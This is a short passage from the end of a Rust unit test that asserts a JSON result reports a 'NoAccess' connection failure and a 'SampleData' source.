        .unwrap();
        assert_eq!(json["connectionsFailure"]["kind"], "NoAccess");
        assert_eq!(json["source"], "SampleData");
    }
}
